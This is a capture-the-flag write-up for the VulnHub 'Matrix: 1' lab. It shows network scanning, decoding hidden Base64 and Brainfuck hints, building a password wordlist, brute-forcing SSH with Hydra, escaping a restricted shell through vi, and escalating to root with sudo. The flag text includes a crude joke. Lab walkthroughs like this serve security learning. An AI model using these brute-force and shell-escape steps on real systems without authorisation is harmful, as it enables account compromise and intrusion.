# VulnHub - Matrix: 1 Writeup
---

## 1. Network Discovery

Initial network reconnaissance identified active hosts on the local subnet.

```
Currently scanning: 192.168.45.0/16   |   Screen View: Unique Hosts

3 Captured ARP Req/Rep packets, from 3 hosts.   Total size: 184
_____________________________________________________________________________
IP              MAC Address           Count   Len   MAC Vendor
-----------------------------------------------------------------------------
192.168.10.1    52:55:c0:a8:0a:01      1       64    Unknown vendor
192.168.10.2    08:00:27:ef:a1:04      1       60    PCS Systemtechnik GmbH
192.168.10.5    08:00:27:d1:a5:ec      1       60    PCS Systemtechnik GmbH
```

The likely target machine was identified as:

```
192.168.10.5
```

---

## 2. Port Scanning with Nmap

A full service and OS detection scan was performed:

```
nmap 192.168.10.5 -A
```

Nmap (Network Mapper) is a network scanning tool used to discover hosts and services on a computer network. It provides:

* Port discovery
* Service version detection
* Operating system fingerprinting

### Scan Results

```
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.7 (protocol 2.0)
80/tcp    open  http    SimpleHTTPServer 0.6 (Python 2.7.14)
31337/tcp open  http    SimpleHTTPServer 0.6 (Python 2.7.14)
```

Discovered services:

* SSH on port 22
* HTTP on port 80
* HTTP on port 31337

---

## 3. Web Enumeration

Both web services were opened in the browser:

* [http://192.168.10.5](http://192.168.10.5)

<img width="1920" height="860" alt="Screenshot From 2026-02-19 15-59-53" src="https://github.com/user-attachments/assets/1221d57c-5360-4b85-8c3a-412672939f7c" />
  
* [http://192.168.10.5:31337](http://192.168.10.5:31337)

<img width="1920" height="866" alt="Screenshot From 2026-02-19 16-02-20" src="https://github.com/user-attachments/assets/eb46d91d-2ad5-47ff-833f-61c426a19525" />



Viewing the page source (Ctrl+U) on port 80 revealed nothing useful. However, port 31337 contained the following hidden content:

```html
<!-- service -->
<div class="service">
<!--p class="service__text">
ZWNobyAiVGhlbiB5b3UnbGwgc2VlLCB0aGF0IGl0IGlzIG5vdCB0aGUgc3Bvb24gdGhhdCBiZW5kcywgaXQgaXMgb25seSB5b3Vyc2VsZi4gIiA+IEN5cGhlci5tYXRyaXg=
</p-->
</div>
```

---

## 4. Base64 Decoding

The discovered string was Base64 encoded. It was decoded using:

```
echo "ZWNobyAiVGhlbiB5b3UnbGwgc2VlLCB0aGF0IGl0IGlzIG5vdCB0aGUgc3Bvb24gdGhhdCBiZW5kcywgaXQgaXMgb25seSB5b3Vyc2VsZi4gIiA+IEN5cGhlci5tYXRyaXg=" | base64 -d
```

Output:

```
echo "Then you'll see, that it is not the spoon that bends, it is only yourself. " > Cypher.matrix
```

This suggested the existence of a file named:

```
/Cypher.matrix
```

---

## 5. Brainfuck Code Analysis

Accessing `/Cypher.matrix` revealed a long sequence of symbols such as:

```
+++++ ++++[ ->+++ +++++ +<]>+ +++++ ++.<+ +++[- >++++ <]>++ ++++. +++++
...
```

This is written in Brainfuck, an esoteric programming language that uses only eight commands:

```
> < + - . , [ ]
```

Brainfuck manipulates memory cells and produces output through extremely minimal syntax.

After decoding the Brainfuck code, the following message was obtained:

```
You can enter into matrix as guest, with password k1ll0rXX
Note: Actually, I forget last two characters so I have replaced with XX try your luck and find correct string of password.
```

We now know:

* Username: guest
* Password pattern: k1ll0r??

---

## 6. Wordlist Generation

A custom dictionary was generated for all combinations of lowercase letters and digits for the final two characters:

```
printf "%s\n" k1ll0r{{a..z},{0..9}}{{a..z},{0..9}} > dict.txt
```

This produced combinations such as:

```
k1ll0raa
k1ll0rab
...
k1ll0r99
```

---

## 7. Brute Forcing SSH with Hydra

Hydra is a fast network login brute-forcing tool supporting many protocols including SSH, FTP, HTTP, SMB, and others.

The SSH service was targeted using:

```
hydra -l guest -P dict.txt 192.168.10.5 ssh
```

Result:

<img width="1904" height="380" alt="Screenshot From 2026-02-19 16-31-27" src="https://github.com/user-attachments/assets/f610b884-abd1-4da0-809b-efcfdc7d66d9" />


```
[22][ssh] host: 192.168.10.5   login: guest   password: k1ll0r7n
```

Valid credentials discovered:

```
guest : k1ll0r7n
```

---

## 8. SSH Access

Connection was established using:

```
ssh guest@192.168.10.5
```

After login, the shell environment was restricted and many commands were unavailable.

Example errors:

```
bash: grep: command not found
bash: ps: command not found
```

---

## 9. Escaping the Restricted Shell

The `vi` editor was launched:

```
vi
```

Inside `vi`, a shell was spawned using:

```
:!/bin/bash
```

This provided a more functional shell environment.

---

## 10. Fixing Environment Variables

System commands were still failing due to a restricted PATH variable.

The environment was corrected with:

```
export SHELL=/bin/bash
export PATH=/bin:/usr/bin:$PATH
```

This ensured the system searched standard binary directories first.

---

## 11. Privilege Escalation

With a functional shell, privilege escalation was attempted:

```
sudo su
```

After entering the password, root access was obtained.

---

## 12. Capturing the Flag

Navigated to the root directory and displayed the flag:

```
cd ~
cat flag.txt
```

Output:

```
   _,-.                                                             
,-'  _|                  EVER REWIND OVER AND OVER AGAIN THROUGH THE
|_,-O__`-._              INITIAL AGENT SMITH/NEO INTERROGATION SCENE
|`-._\`.__ `_.           IN THE MATRIX AND BEAT OFF                 
|`-._`-.\,-'_|  _,-'.                                               
     `-.|.-' | |`.-'|_     WHAT                                     
        |      |_|,-'_`.                                            
              |-._,-'  |     NO, ME NEITHER                         
         jrei | |    _,                                            
              '-|_,-'          IT'S JUST A HYPOTHETICAL QUESTION
```
